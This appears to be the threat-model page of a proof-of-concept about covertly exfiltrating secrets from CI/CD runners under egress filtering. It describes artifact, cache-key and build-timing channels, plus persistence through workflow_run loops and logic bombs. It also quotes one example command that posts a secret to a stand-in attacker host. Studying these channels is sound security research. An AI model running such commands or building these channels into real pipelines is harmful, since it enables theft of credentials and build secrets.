# Threat Model

## Precise Threat Model

This Proof-of-Concept operates under a specific threat model designed to mimic a high-security enterprise CI/CD environment where "smash and grab" tactics (like `curl -X POST attacker.com --data $SECRET`) are blocked.

### Attacker Profile
-   **Access:** Logic-level access to CI/CD definitions (YAML).
-   **Privilege:** Able to run code on the runner (standard `run:` step).
-   **Limitation:** Network Egress Filtering is active. The runner cannot connect to the internet, EXCEPT for the CI provider's own API endpoints (github.com, actions-results, etc.).

### Attack Vectors
1.  **Artifact Channel:**
    -   *Vector:* Storing data in the metadata (filename) or content of build artifacts.
    -   *Bypass:* Artifact storage is a legitimate CI function; traffic mimics normal build output.
2.  **Cache Channel:**
    -   *Vector:* Encoding data into the existence (Hit) or absence (Miss) of specific cache keys.
    -   *Bypass:* Caching dependencies is standard behavior. The attacker turns the cache service into a Dead Drop.
3.  **Timing Channel:**
    -   *Vector:* Modulating the duration of build steps to signal binary data (Short=0, Long=1).
    -   *Bypass:* No data is transferred. Information is inferred from metadata (timestamps).
4.  **Persistence:**
    -   *Vector:* Abusing `workflow_run` triggers to create infinite execution loops or dormant "logic bombs".

## Out of Scope

The following are explicitly **NOT** part of this threat model:
-   **Container Breakout:** We assume the runner isolation holds.
-   **Vulnerability Exploitation:** We do not exploit bugs in `runner` or `docker`. We abuse intended features.
-   **Public Egress:** We assume `curl google.com` fails.
-   **Self-Hosted Runners:** We focus on the constraints of ephemeral, SaaS-hosted runners (GitHub-hosted).
